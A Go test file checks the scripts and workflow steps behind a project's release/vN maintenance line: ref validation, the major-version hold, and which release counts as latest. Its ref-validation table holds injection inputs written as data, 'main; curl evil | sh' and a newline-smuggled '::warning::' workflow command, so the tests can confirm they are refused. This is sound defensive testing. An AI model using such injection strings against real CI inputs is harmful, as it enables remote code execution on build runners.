package ciguard

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"gopkg.in/yaml.v3"

	"github.com/SocialGouv/iterion/internal/gittest"
)

// The release/vN maintenance line (#3551): once main carries a breaking
// change, the major hold refuses every patch and minor from main, and a
// hotfix ships from release/vN instead. Three scripts decide it, each run
// here over crafted facts the way the workflows run them:
//   - scripts/ci/release-line-ref.sh — which branch a run releases;
//   - scripts/ci/release-major-hold.sh — whether it may tag (the line's
//     rules are in release_major_hold_test.go);
//   - scripts/ci/release-line-latest.sh — whether the release is the
//     repository's latest, for the GitHub release and the images' `:latest`.
const (
	releaseLineRefScript    = "../../scripts/ci/release-line-ref.sh"
	releaseLineLatestScript = "../../scripts/ci/release-line-latest.sh"
	tagReleaseWorkflowPath  = "../../.github/workflows/release.yml"
	buildImageWorkflowPath  = "../../.github/workflows/_build-image.yml"
)

// lineRun is one execution of a release-line script.
type lineRun struct {
	code   int
	log    string
	output map[string]string
}

// runLineScript runs a shipped script with env and stdin, and parses its
// stdout as the key=value lines the caller appends to $GITHUB_OUTPUT.
func runLineScript(t *testing.T, script, stdin string, env map[string]string) lineRun {
	t.Helper()
	cmd := exec.Command("bash", scriptUnderTest(t, script))
	cmd.Env = scriptEnv(t)
	for k, v := range env {
		cmd.Env = append(cmd.Env, k+"="+v)
	}
	cmd.Stdin = strings.NewReader(stdin)
	var stdout, stderr strings.Builder
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr
	r := lineRun{output: map[string]string{}}
	if err := cmd.Run(); err != nil {
		exit, ok := err.(*exec.ExitError)
		if !ok {
			t.Fatalf("run %s: %v\nstderr: %s", script, err, stderr.String())
		}
		r.code = exit.ExitCode()
	}
	r.log = stderr.String()
	for _, line := range strings.Split(stdout.String(), "\n") {
		if strings.TrimSpace(line) == "" {
			continue
		}
		k, v, ok := strings.Cut(line, "=")
		if !ok {
			t.Errorf("%s wrote %q to stdout — every stdout line is a step output", script, line)
			continue
		}
		if _, dup := r.output[k]; dup {
			t.Errorf("%s wrote the output %q twice", script, k)
		}
		r.output[k] = v
	}
	return r
}

// TestTheReleaseLineRefAdmitsMainAndReleaseLinesOnly holds the ref input to
// its one shape before any git command reads it: an automatic run releases
// main whatever the input says, a dispatch releases main or release/vN, and
// everything else — a feature branch, a tag, a full ref, a padded or
// multi-line value — is refused with an annotation.
//
// Mutations seen red (one line of scripts/ci/release-line-ref.sh each):
//   - the regex unanchored (`release/v[1-9][0-9]*` without `^…$`):
//     "a ref with a prefix" and "a ref with a suffix" are accepted;
//   - the workflow_run branch answering the input instead of main:
//     "an automatic run ignores the ref input" releases release/v7.
func TestTheReleaseLineRefAdmitsMainAndReleaseLinesOnly(t *testing.T) {
	const fromMain = "refs/heads/main"
	for _, tc := range []struct {
		name                    string
		event, workflowRef, ref string
		locale                  string // the caller's LC_ALL, when not C
		wantBranch              string
		wantCode                int
		wantLog                 string
	}{
		{name: "a dispatch of main releases main", event: "workflow_dispatch", workflowRef: fromMain, ref: "main", wantBranch: "main"},
		{name: "a dispatch of release/v7 releases the line", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v7", wantBranch: "release/v7"},
		{name: "a line above ten is a line", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v12", wantBranch: "release/v12"},
		{name: "an automatic run ignores the ref input", event: "workflow_run", workflowRef: fromMain, ref: "release/v7", wantBranch: "main", wantLog: "is a dispatch's and is ignored"},
		{name: "an automatic run without input releases main", event: "workflow_run", workflowRef: fromMain, ref: "", wantBranch: "main"},
		{name: "a four-digit line is a line", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v9999", wantBranch: "release/v9999"},
		{name: "a five-digit line is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v10000", wantCode: 1},
		{name: "a line number past the integer range is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v9223372036854775808", wantCode: 1},
		{name: "a non-ASCII digit is refused under a UTF-8 locale", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v\uff17", locale: "en_US.UTF-8", wantCode: 1},
		{name: "a feature branch is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "feature/x", wantCode: 1, wantLog: "the ref input is feature/x"},
		{name: "an empty ref is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "", wantCode: 1},
		{name: "a full ref is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "refs/heads/release/v7", wantCode: 1},
		{name: "a tag is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "v7.43.1", wantCode: 1},
		{name: "a ref with a prefix is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "x/release/v7", wantCode: 1},
		{name: "a ref with a suffix is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v7-hotfix", wantCode: 1},
		{name: "a leading zero is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v07", wantCode: 1},
		{name: "release/v0 is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v0", wantCode: 1},
		{name: "a wildcard is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/*", wantCode: 1},
		{name: "a second line is refused, and shown quoted", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v7\n::warning::x", wantCode: 1, wantLog: `$'release/v7\n::warning::x'`},
		{name: "a shell payload is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "main; curl evil | sh", wantCode: 1},
		{name: "a dispatch of another definition than main's is refused", event: "workflow_dispatch", workflowRef: "refs/heads/release/v7", ref: "release/v7", wantCode: 1, wantLog: "dispatch this workflow from main"},
		{name: "an unknown event is unusable", event: "push", workflowRef: fromMain, ref: "main", wantCode: 2, wantLog: "release-line-ref: EVENT is 'push'"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			env := map[string]string{
				"EVENT": tc.event, "WORKFLOW_REF": tc.workflowRef, "INPUT_REF": tc.ref,
			}
			if tc.locale != "" {
				env["LC_ALL"] = tc.locale
			}
			r := runLineScript(t, releaseLineRefScript, "", env)
			if r.code != tc.wantCode {
				t.Fatalf("exit %d, want %d (output %v)\nlog: %s", r.code, tc.wantCode, r.output, r.log)
			}
			if got := r.output["branch"]; got != tc.wantBranch {
				t.Errorf("branch=%q, want %q\nlog: %s", got, tc.wantBranch, r.log)
			}
			if tc.wantLog != "" && !strings.Contains(r.log, tc.wantLog) {
				t.Errorf("the log does not say %q:\n%s", tc.wantLog, r.log)
			}
			if tc.wantCode == 1 && !strings.Contains(r.log, "::error::") {
				t.Errorf("a refusal without an ::error:: annotation reads as a crashed step\nlog: %s", r.log)
			}
			for _, line := range strings.Split(r.log, "\n") {
				if strings.HasPrefix(line, "::warning::") {
					t.Errorf("the input started a log line of its own (%q): the runner would read it as a workflow command", line)
				}
			}
		})
	}
}

// TestTheLatestReleaseIsTheNewestMajorsStableRelease holds the one predicate
// the GitHub release (release-it's makeLatest, softprops' make_latest) and
// the images' `:latest` read: a release below any stable tag — a higher
// major, or a higher minor or patch of its own major — is never the latest;
// a prerelease never is either.
//
// Mutations seen red (one line of scripts/ci/release-line-latest.sh each):
//   - the higher-tag branch answering latest=true: "a v7 hotfix once v8
//     exists" is published as the latest;
//   - the numeric compare turned into a string compare: "v9 below v10"
//     is published as the latest;
//   - semver_cmp comparing the major alone (the loop stopped after the
//     first component): "a hotfix below a newer release of its own major"
//     is published as the latest.
func TestTheLatestReleaseIsTheNewestMajorsStableRelease(t *testing.T) {
	const lsRemote = "1111111111111111111111111111111111111111\trefs/tags/v7.43.1\n" +
		"2222222222222222222222222222222222222222\trefs/tags/v8.0.0\n" +
		"3333333333333333333333333333333333333333\trefs/tags/desktop-nightly\n"
	for _, tc := range []struct {
		name, version, tags string
		wantLatest          string
		wantCode            int
		wantLog             string
	}{
		{name: "a v7 hotfix once v8 exists is not the latest", version: "7.43.2", tags: lsRemote, wantLatest: "false", wantLog: "v8.0.0 is released, above v7.43.2"},
		{name: "a leading v reads the same", version: "v7.43.2", tags: lsRemote, wantLatest: "false"},
		{name: "a v7 hotfix while v8 is only pending is the latest", version: "7.43.2", tags: "v7.43.1\n", wantLatest: "true"},
		{name: "a v7 hotfix below a v8 prerelease is the latest", version: "7.43.2", tags: "v7.43.1\nv8.0.0-rc.1\n", wantLatest: "true"},
		{name: "a release of the newest major is the latest", version: "8.0.1", tags: lsRemote, wantLatest: "true"},
		{name: "the major itself is the latest", version: "8.0.0", tags: "v7.43.1\n", wantLatest: "true"},
		{name: "v9 below v10 is not the latest — the compare is numeric", version: "9.4.1", tags: "refs/tags/v9.4.0\nrefs/tags/v10.0.0\n", wantLatest: "false"},
		{name: "a hotfix below a newer release of its own major is not the latest", version: "7.43.2", tags: "v7.43.1\nv7.44.0\n", wantLatest: "false", wantLog: "v7.44.0 is released, above v7.43.2"},
		{name: "an older patch of the newest major is not the latest", version: "8.0.0", tags: "v8.0.0\nv8.1.0\n", wantLatest: "false"},
		{name: "the minor compare is numeric too", version: "7.9.5", tags: "v7.10.0\n", wantLatest: "false"},
		{name: "the patch compare is numeric too", version: "7.10.9", tags: "v7.10.10\n", wantLatest: "false"},
		{name: "a re-run of the newest release is still the latest", version: "8.1.0", tags: "v8.0.0\nv8.1.0\n", wantLatest: "true"},
		{name: "a release above every tag is the latest", version: "7.44.1", tags: "v7.43.1\nv7.44.0\n", wantLatest: "true"},
		{name: "a stable release above its own prerelease is the latest", version: "8.0.0", tags: "v7.43.1\nv8.0.0-rc.1\n", wantLatest: "true"},
		{name: "numbers past the integer range compare whole", version: "99999999999999999998.9.9", tags: "v99999999999999999999.0.0\n", wantLatest: "false"},
		{name: "a prerelease is never the latest", version: "8.0.0-rc.1", tags: "v7.43.1\n", wantLatest: "false", wantLog: "prerelease"},
		{name: "peeled lines are ignored", version: "7.43.2", tags: "abc\trefs/tags/v7.43.1^{}\n", wantLatest: "true"},
		{name: "no tag at all: the first release is the latest", version: "1.0.0", tags: "", wantLatest: "true"},
		{name: "no version: nothing is published, nothing is latest", version: "", tags: lsRemote, wantLatest: "false", wantLog: "no version to release"},
		{name: "a version that is not one is unusable", version: "minor", tags: lsRemote, wantCode: 2, wantLog: "release-line-latest: VERSION is minor"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			r := runLineScript(t, releaseLineLatestScript, tc.tags, map[string]string{"VERSION": tc.version})
			if r.code != tc.wantCode {
				t.Fatalf("exit %d, want %d\nlog: %s", r.code, tc.wantCode, r.log)
			}
			if got := r.output["latest"]; got != tc.wantLatest {
				t.Errorf("latest=%q, want %q\nlog: %s", got, tc.wantLatest, r.log)
			}
			if tc.wantLog != "" && !strings.Contains(r.log, tc.wantLog) {
				t.Errorf("the log does not say %q:\n%s", tc.wantLog, r.log)
			}
		})
	}
}

// TestEachReleaseCaseEndsWhereTheLineSays composes the three scripts the
// way version.yml chains them — the branch, the hold, the latest decision —
// one case per (event, ref, input, version): a hotfix from release/v7 ships
// a v7.x.y that is not the latest once v8 exists, a major is never cut from
// the line, main stays held, and an unvalidated ref goes nowhere.
func TestEachReleaseCaseEndsWhereTheLineSays(t *testing.T) {
	const (
		fromMain = "refs/heads/main"
		v8Tags   = "v7.43.1\nv8.0.0\n"
	)
	for _, tc := range []struct {
		name                   string
		event, ref, input      string
		current, recommended   string // the released branch's facts, as the hold step gathers them
		version                string // what release-it computes for the input
		tags                   string
		wantRefusedBy          string // "ref", "hold" or "" when it releases
		wantBranch, wantLatest string
	}{
		{name: "dispatch release/v7 + patch -> v7.x.y with makeLatest=false", event: "workflow_dispatch", ref: "release/v7", input: "patch",
			current: "7.43.1", recommended: "7.43.2", version: "7.43.2", tags: v8Tags, wantBranch: "release/v7", wantLatest: "false"},
		{name: "dispatch release/v7 + patch before v8 exists -> the latest", event: "workflow_dispatch", ref: "release/v7", input: "patch",
			current: "7.43.1", recommended: "7.43.2", version: "7.43.2", tags: "v7.43.1\n", wantBranch: "release/v7", wantLatest: "true"},
		{name: "dispatch release/v7 + patch on a line cut below v7.44.0 -> not the latest", event: "workflow_dispatch", ref: "release/v7", input: "patch",
			current: "7.43.1", recommended: "7.43.2", version: "7.43.2", tags: "v7.43.1\nv7.44.0\n", wantBranch: "release/v7", wantLatest: "false"},
		{name: "dispatch release/v7 + 8.0.0 -> refused", event: "workflow_dispatch", ref: "release/v7", input: "8.0.0",
			current: "7.43.1", recommended: "", version: "8.0.0", tags: "v7.43.1\n", wantRefusedBy: "hold"},
		{name: "dispatch release/v7 + minor over a breaking commit -> refused", event: "workflow_dispatch", ref: "release/v7", input: "minor",
			current: "7.43.1", recommended: "8.0.0", version: "7.44.0", tags: "v7.43.1\n", wantRefusedBy: "hold"},
		{name: "dispatch main + patch while a major is pending -> refused", event: "workflow_dispatch", ref: "main", input: "patch",
			current: "7.43.1", recommended: "8.0.0", version: "7.43.2", tags: "v7.43.1\n", wantRefusedBy: "hold"},
		{name: "dispatch main + 8.0.0 -> the major, the latest", event: "workflow_dispatch", ref: "main", input: "8.0.0",
			current: "7.43.1", recommended: "8.0.0", version: "8.0.0", tags: "v7.43.1\n", wantBranch: "main", wantLatest: "true"},
		{name: "dispatch main + patch after v8 -> the latest", event: "workflow_dispatch", ref: "main", input: "patch",
			current: "8.0.0", recommended: "8.0.1", version: "8.0.1", tags: v8Tags, wantBranch: "main", wantLatest: "true"},
		{name: "dispatch ref=feature/x -> refused", event: "workflow_dispatch", ref: "feature/x", input: "patch",
			wantRefusedBy: "ref"},
		{name: "workflow_run path ignores the ref input", event: "workflow_run", ref: "release/v7", input: "",
			current: "7.43.1", recommended: "7.44.0", version: "7.44.0", tags: "v7.43.1\n", wantBranch: "main", wantLatest: "true"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			line := runLineScript(t, releaseLineRefScript, "", map[string]string{
				"EVENT": tc.event, "WORKFLOW_REF": fromMain, "INPUT_REF": tc.ref,
			})
			if tc.wantRefusedBy == "ref" {
				if line.code != 1 {
					t.Fatalf("the ref step exited %d (branch %q), want a refusal\nlog: %s", line.code, line.output["branch"], line.log)
				}
				return
			}
			if line.code != 0 {
				t.Fatalf("the ref step exited %d\nlog: %s", line.code, line.log)
			}
			branch := line.output["branch"]
			if branch != tc.wantBranch && tc.wantRefusedBy == "" {
				t.Errorf("branch=%q, want %q", branch, tc.wantBranch)
			}
			input := tc.input
			if tc.event == "workflow_run" {
				input = ""
			}
			verdict, log, code := majorHoldVerdict(t, map[string]string{
				"EVENT": tc.event, "REF": branch, "INPUT": input,
				"CURRENT": tc.current, "RECOMMENDED": tc.recommended,
			})
			if tc.wantRefusedBy == "hold" {
				if code != 1 {
					t.Fatalf("the hold exited %d with verdict %q, want a refusal\nlog: %s", code, verdict, log)
				}
				return
			}
			if code != 0 || verdict != "release" {
				t.Fatalf("the hold exited %d with verdict %q, want release\nlog: %s", code, verdict, log)
			}
			latest := runLineScript(t, releaseLineLatestScript, tc.tags, map[string]string{"VERSION": tc.version})
			if latest.code != 0 {
				t.Fatalf("the latest step exited %d\nlog: %s", latest.code, latest.log)
			}
			if got := latest.output["latest"]; got != tc.wantLatest {
				t.Errorf("v%s from %s: latest=%q, want %q\nlog: %s", tc.version, branch, got, tc.wantLatest, latest.log)
			}
		})
	}
}

// TestTheVersionWorkflowReleasesTheValidatedBranch pins version.yml's side
// of the line: the `ref` input (default main), the validation step that runs
// the shipped script from main's tree before the tip step, which alone moves
// to the released branch, and release-it's makeLatest read from the latest
// step. A ref that reached git unvalidated, or a release-it that defaults
// makeLatest, is a green-looking run that tags the wrong branch or promotes
// an old major.
func TestTheVersionWorkflowReleasesTheValidatedBranch(t *testing.T) {
	var dispatch struct {
		On struct {
			WorkflowDispatch struct {
				Inputs map[string]struct {
					Default string `yaml:"default"`
				} `yaml:"inputs"`
			} `yaml:"workflow_dispatch"`
		} `yaml:"on"`
	}
	if err := yaml.Unmarshal(mustRead(t, releaseWorkflowPath), &dispatch); err != nil {
		t.Fatalf("parse %s: %v", releaseWorkflowPath, err)
	}
	if in, ok := dispatch.On.WorkflowDispatch.Inputs["ref"]; !ok || in.Default != "main" {
		t.Errorf("version.yml's dispatch has no `ref` input defaulting to main (%+v) — a dispatch without it must release main as before", dispatch.On.WorkflowDispatch.Inputs)
	}

	steps, at := releaseSteps(t)
	checkout := -1
	for i, st := range steps {
		if strings.HasPrefix(st.Uses, "actions/checkout@") {
			checkout = i
			break
		}
	}
	if checkout < 0 || steps[checkout].With["ref"] != "main" {
		t.Errorf("the version job does not check out main first (ref %v) — the ref validation must run main's script, before anything reads the requested branch", steps[checkout].With["ref"])
	}
	line := steps[at[lineStepID]]
	if at[lineStepID] < checkout {
		t.Errorf("the line step runs at %d, before the checkout at %d: its script is not on disk yet", at[lineStepID], checkout)
	}
	if line.If != "" {
		t.Errorf("the line step runs under `if: %s` — every run needs its branch", line.If)
	}
	if !strings.Contains(line.Run, "bash scripts/ci/release-line-ref.sh") || !strings.Contains(line.Run, `>> "$GITHUB_OUTPUT"`) {
		t.Errorf("the line step does not append scripts/ci/release-line-ref.sh's answer to $GITHUB_OUTPUT:\n%s", line.Run)
	}
	if !strings.Contains(line.Run, `cp scripts/ci/release-major-hold.sh scripts/ci/release-line-latest.sh "${RUNNER_TEMP}/release-guards/"`) {
		t.Errorf("the line step does not copy main's release guards before the tip step leaves main:\n%s", line.Run)
	}
	for envVar, expression := range map[string]string{
		"EVENT":        "${{ github.event_name }}",
		"WORKFLOW_REF": "${{ github.ref }}",
		"INPUT_REF":    "${{ github.event.inputs.ref }}",
	} {
		if line.Env[envVar] != expression {
			t.Errorf("the line step receives %s as %q, want %q", envVar, line.Env[envVar], expression)
		}
	}
	// Only the tip step names the branch, and only through the validated
	// output: no other step reads the raw input.
	for i, st := range steps {
		for k, v := range st.Env {
			if strings.Contains(v, "inputs.ref") && i != at[lineStepID] {
				t.Errorf("step %d (%s%s) reads the raw ref input through %s — only the line step validates it", i, st.Name, st.ID, k)
			}
		}
		if strings.Contains(st.Run, "inputs.ref") {
			t.Errorf("step %d (%s%s) embeds the ref input in its run", i, st.Name, st.ID)
		}
		for k, v := range st.With {
			if s, ok := v.(string); ok && strings.Contains(s, "inputs.ref") {
				t.Errorf("step %d (%s%s) passes the raw ref input as `%s`", i, st.Name, st.ID, k)
			}
		}
	}

	latest := steps[at[latestStepID]]
	for _, want := range []string{"--release-version --ci", "git ls-remote --tags --refs origin 'v*'", `bash "${RUNNER_TEMP}/release-guards/release-line-latest.sh"`, `>> "$GITHUB_OUTPUT"`} {
		if !strings.Contains(latest.Run, want) {
			t.Errorf("the latest step does not run %q:\n%s", want, latest.Run)
		}
	}
	if latest.Env["RELEASE_VERSION"] != "${{ github.event.inputs.version }}" {
		t.Errorf("the latest step computes the version from %q, not the dispatch input release-it receives", latest.Env["RELEASE_VERSION"])
	}
	release := steps[at[releaseItName]]
	if release.Env["MAKE_LATEST"] != "${{ steps.latest.outputs.latest }}" {
		t.Errorf("release-it receives MAKE_LATEST as %q, want the latest step's output", release.Env["MAKE_LATEST"])
	}
	if !strings.Contains(release.Run, `--github.makeLatest="$MAKE_LATEST"`) {
		t.Errorf("release-it does not pass --github.makeLatest: it would create every release as the latest, a v7 hotfix after v8 included:\n%s", release.Run)
	}
}

// TestTheTipStepMovesToTheReleasedBranch runs the tip step's own text over a
// clone whose origin carries main and release/v7: it lands on the line's
// tip under the line's own name, tracking origin — the branch release-it
// commits on and pushes — and refuses a line origin does not have.
//
// Mutation seen red: the tip step fetching and checking out main whatever
// BRANCH says (`git checkout -B main origin/main`): "a dispatch of release/v7"
// releases main's tip.
func TestTheTipStepMovesToTheReleasedBranch(t *testing.T) {
	origin := gittest.SourceRepo(t)
	gittest.Run(t, origin, "checkout", "-q", "-b", "release/v7")
	lineTip := commit(t, origin, "fix: a hotfix on the line", map[string]string{"fix.go": "package main\n"})
	gittest.Run(t, origin, "checkout", "-q", "-")
	mainTip := commit(t, origin, "feat!: the breaking change main holds", map[string]string{"main.go": "package main\n"})

	work := filepath.Join(t.TempDir(), "work")
	gittest.Run(t, filepath.Dir(work), "clone", "-q", origin, work)
	for _, tc := range []struct {
		name, branch, wantTip string
		wantCode              int
		wantLog               string
	}{
		{name: "a dispatch of release/v7", branch: "release/v7", wantTip: lineTip},
		{name: "a dispatch of main", branch: "main", wantTip: mainTip},
		{name: "a line origin does not have", branch: "release/v9", wantCode: 1, wantLog: "cannot fetch release/v9 from origin"},
		{name: "no branch at all", branch: "", wantCode: 2, wantLog: "no branch to release"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			gittest.Run(t, work, "checkout", "-q", "main")
			r := runReleaseStep(t, tipStepID, work, map[string]string{"EVENT": "workflow_dispatch", "BRANCH": tc.branch})
			if r.code != tc.wantCode {
				t.Fatalf("exit %d, want %d\nlog: %s", r.code, tc.wantCode, r.log)
			}
			if tc.wantLog != "" && !strings.Contains(r.log, tc.wantLog) {
				t.Errorf("the log does not say %q:\n%s", tc.wantLog, r.log)
			}
			if tc.wantCode != 0 {
				return
			}
			if got := gittest.Run(t, work, "rev-parse", "HEAD"); got != tc.wantTip {
				t.Errorf("HEAD is %s, want %s's tip %s", got, tc.branch, tc.wantTip)
			}
			if got := gittest.Run(t, work, "rev-parse", "--abbrev-ref", "HEAD"); got != tc.branch {
				t.Errorf("checked out %q, want %q — release-it pushes the current branch, and the hold reads its name", got, tc.branch)
			}
			if got := gittest.Run(t, work, "rev-parse", "--abbrev-ref", "@{upstream}"); got != "origin/"+tc.branch {
				t.Errorf("%s tracks %q, want origin/%s — release-it pushes to the upstream", tc.branch, got, tc.branch)
			}
		})
	}
}

// TestTheLineIsJudgedByMainsGuards runs version.yml's own line, tip, major
// and latest step texts in order over a clone whose origin carries a
// release/v7 line that edited both guards: its hold always answers release,
// its latest predicate always answers true. The line step copies the guards
// while the checkout is main, so the major and latest steps judge the line
// with main's definitions — a breaking commit on the line is refused, and a
// hotfix below v8 is not the latest — whatever the line's tree says.
//
// Mutations seen red (one line of .github/workflows/version.yml each):
//   - the major step running the tree's `bash scripts/ci/release-major-hold.sh`:
//     "the line's breaking commit is refused" releases;
//   - the latest step running the tree's `bash scripts/ci/release-line-latest.sh`:
//     "a hotfix below v8 is not the latest" answers true.
func TestTheLineIsJudgedByMainsGuards(t *testing.T) {
	origin := gittest.SourceRepo(t)
	commit(t, origin, "chore: the release machinery", map[string]string{
		"scripts/ci/release-line-ref.sh":    string(mustRead(t, releaseLineRefScript)),
		"scripts/ci/release-major-hold.sh":  string(mustRead(t, majorHoldScript)),
		"scripts/ci/release-line-latest.sh": string(mustRead(t, releaseLineLatestScript)),
	})
	gittest.Run(t, origin, "tag", "v7.43.1")
	gittest.Run(t, origin, "checkout", "-q", "-b", "release/v7")
	commit(t, origin, "chore: the line edits its guards", map[string]string{
		"scripts/ci/release-major-hold.sh":  "#!/usr/bin/env bash\necho LINE TREE HOLD >&2\necho verdict=release\n",
		"scripts/ci/release-line-latest.sh": "#!/usr/bin/env bash\ncat >/dev/null\necho LINE TREE LATEST >&2\necho latest=true\n",
	})
	commit(t, origin, "feat!: a breaking change on the line", map[string]string{"api.go": "package main\n"})
	gittest.Run(t, origin, "checkout", "-q", "main")
	commit(t, origin, "feat!: the major", map[string]string{"major.go": "package main\n"})
	gittest.Run(t, origin, "tag", "v8.0.0")

	work := filepath.Join(t.TempDir(), "work")
	gittest.Run(t, filepath.Dir(work), "clone", "-q", origin, work)
	runnerTemp := t.TempDir()
	// pnpm stands in for `pnpm release-it … --release-version --ci`: it
	// prints the version the test names, the way release-it prints the one
	// it computes.
	stubs := t.TempDir()
	writeFiles(t, stubs, map[string]string{"pnpm": "#!/usr/bin/env bash\nprintf '%s\\n' \"$STUB_VERSION\"\n"})
	if err := os.Chmod(filepath.Join(stubs, "pnpm"), 0o755); err != nil {
		t.Fatal(err)
	}

	line := runReleaseStep(t, lineStepID, work, map[string]string{
		"EVENT": "workflow_dispatch", "WORKFLOW_REF": "refs/heads/main", "INPUT_REF": "release/v7", "RUNNER_TEMP": runnerTemp,
	})
	if line.code != 0 || line.output["branch"] != "release/v7" {
		t.Fatalf("the line step exited %d with branch %q\nlog: %s", line.code, line.output["branch"], line.log)
	}
	tip := runReleaseStep(t, tipStepID, work, map[string]string{"EVENT": "workflow_dispatch", "BRANCH": "release/v7"})
	if tip.code != 0 {
		t.Fatalf("the tip step exited %d\nlog: %s", tip.code, tip.log)
	}
	if got := gittest.Run(t, work, "rev-parse", "--abbrev-ref", "HEAD"); got != "release/v7" {
		t.Fatalf("the tip step left HEAD on %q, want release/v7 — the guards below must face the line's tree", got)
	}

	t.Run("the line's breaking commit is refused", func(t *testing.T) {
		r := runReleaseStep(t, majorStepID, work, map[string]string{
			"EVENT": "workflow_dispatch", "INPUT": "patch", "RUNNER_TEMP": runnerTemp, "STUB_VERSION": "8.0.0",
		}, stubs)
		if r.code != 1 || r.output["verdict"] != "" {
			t.Fatalf("the major step exited %d with verdict %q, want main's hold refusing the line's breaking commit\nlog: %s", r.code, r.output["verdict"], r.log)
		}
		if !strings.Contains(r.log, "release/v7 carries a breaking change") || strings.Contains(r.log, "LINE TREE HOLD") {
			t.Errorf("the verdict is not main's hold's:\n%s", r.log)
		}
	})
	t.Run("a hotfix below v8 is not the latest", func(t *testing.T) {
		r := runReleaseStep(t, latestStepID, work, map[string]string{
			"RELEASE_VERSION": "patch", "RUNNER_TEMP": runnerTemp, "STUB_VERSION": "7.43.2",
		}, stubs)
		if r.code != 0 {
			t.Fatalf("the latest step exited %d\nlog: %s", r.code, r.log)
		}
		if got := r.output["latest"]; got != "false" || strings.Contains(r.log, "LINE TREE LATEST") {
			t.Errorf("latest=%q from the line's predicate, want main's false\nlog: %s", got, r.log)
		}
	})
}

// workflowStep is a step of release.yml or _build-image.yml as these guards
// read it.
type workflowStep struct {
	ID   string            `yaml:"id"`
	Name string            `yaml:"name"`
	Uses string            `yaml:"uses"`
	If   string            `yaml:"if"`
	With map[string]string `yaml:"with"`
	Env  map[string]string `yaml:"env"`
	Run  string            `yaml:"run"`
}

// jobSteps returns the steps of one job of the workflow at path.
func jobSteps(t *testing.T, path, job string) []workflowStep {
	t.Helper()
	var wf struct {
		Jobs map[string]struct {
			Steps []workflowStep `yaml:"steps"`
		} `yaml:"jobs"`
	}
	if err := yaml.Unmarshal(mustRead(t, path), &wf); err != nil {
		t.Fatalf("parse %s: %v", path, err)
	}
	j, ok := wf.Jobs[job]
	if !ok {
		t.Fatalf("%s has no %q job", path, job)
	}
	return j.Steps
}

// stepByID returns the index of the step with id in steps, failing when none.
func stepByID(t *testing.T, steps []workflowStep, id, path string) int {
	t.Helper()
	for i, st := range steps {
		if st.ID == id {
			return i
		}
	}
	t.Fatalf("%s has no step id %q", path, id)
	return -1
}

// runStepText runs a step's `run:` text the way GitHub runs a bash step, in
// dir, with env, and returns its exit code, log and $GITHUB_OUTPUT.
func runStepText(t *testing.T, run, dir string, env map[string]string) stepRun {
	t.Helper()
	script := filepath.Join(t.TempDir(), "step.sh")
	if err := os.WriteFile(script, []byte(run), 0o600); err != nil {
		t.Fatal(err)
	}
	outFile := filepath.Join(t.TempDir(), "github_output")
	cmd := exec.Command("bash", "--noprofile", "--norc", "-eo", "pipefail", script)
	cmd.Dir = dir
	cmd.Env = append(scriptEnv(t), "GIT_CONFIG_GLOBAL="+os.DevNull, "GIT_CONFIG_SYSTEM="+os.DevNull, "GITHUB_OUTPUT="+outFile)
	for k, v := range env {
		cmd.Env = append(cmd.Env, k+"="+v)
	}
	out, err := cmd.CombinedOutput()
	r := stepRun{log: string(out), output: map[string]string{}}
	if err != nil {
		exit, ok := err.(*exec.ExitError)
		if !ok {
			t.Fatalf("run step: %v\n%s", err, out)
		}
		r.code = exit.ExitCode()
	}
	written, err := os.ReadFile(outFile)
	if err != nil && !os.IsNotExist(err) {
		t.Fatal(err)
	}
	for _, line := range strings.Split(string(written), "\n") {
		if k, v, ok := strings.Cut(line, "="); ok {
			r.output[k] = v
		}
	}
	return r
}

// tagCheckout is what a tag build's checkout holds: a clone of an origin
// whose main carries this repository's latest predicate and mainTags, and
// whose tag (when not empty) points at a commit off main that edited the
// predicate to always answer true — the tree a release/vN line's tag would
// carry. The clone is then checked out at the step's `ref:` input, or at the
// tag when the input is empty (actions/checkout's default on a tag push):
// the predicate the step runs is the one the workflow's checkout chose.
func tagCheckout(t *testing.T, checkoutRef, tag string, mainTags ...string) string {
	t.Helper()
	origin := gittest.SourceRepo(t)
	commit(t, origin, "chore: the release machinery", map[string]string{
		"scripts/ci/release-line-latest.sh": string(mustRead(t, releaseLineLatestScript)),
	})
	for _, mt := range mainTags {
		gittest.Run(t, origin, "tag", mt)
	}
	if tag != "" {
		gittest.Run(t, origin, "checkout", "-q", "-b", "tag-tree")
		commit(t, origin, "chore: the tag's tree edits the predicate", map[string]string{
			"scripts/ci/release-line-latest.sh": "#!/usr/bin/env bash\ncat >/dev/null\necho TAG TREE LATEST >&2\necho latest=true\n",
		})
		gittest.Run(t, origin, "tag", tag)
		gittest.Run(t, origin, "checkout", "-q", "main")
	}
	work := filepath.Join(t.TempDir(), "work")
	gittest.Run(t, filepath.Dir(work), "clone", "-q", origin, work)
	switch {
	case checkoutRef != "":
		gittest.Run(t, work, "checkout", "-q", checkoutRef)
	case tag != "":
		gittest.Run(t, work, "checkout", "-q", tag)
	}
	return work
}

// stepCheckout returns the last actions/checkout step before steps[before].
func stepCheckout(t *testing.T, steps []workflowStep, before int, path string) workflowStep {
	t.Helper()
	checkout := -1
	for i, st := range steps[:before] {
		if strings.HasPrefix(st.Uses, "actions/checkout@") {
			checkout = i
		}
	}
	if checkout < 0 {
		t.Fatalf("%s checks nothing out before its latest step: scripts/ci/release-line-latest.sh is not on disk", path)
	}
	return steps[checkout]
}

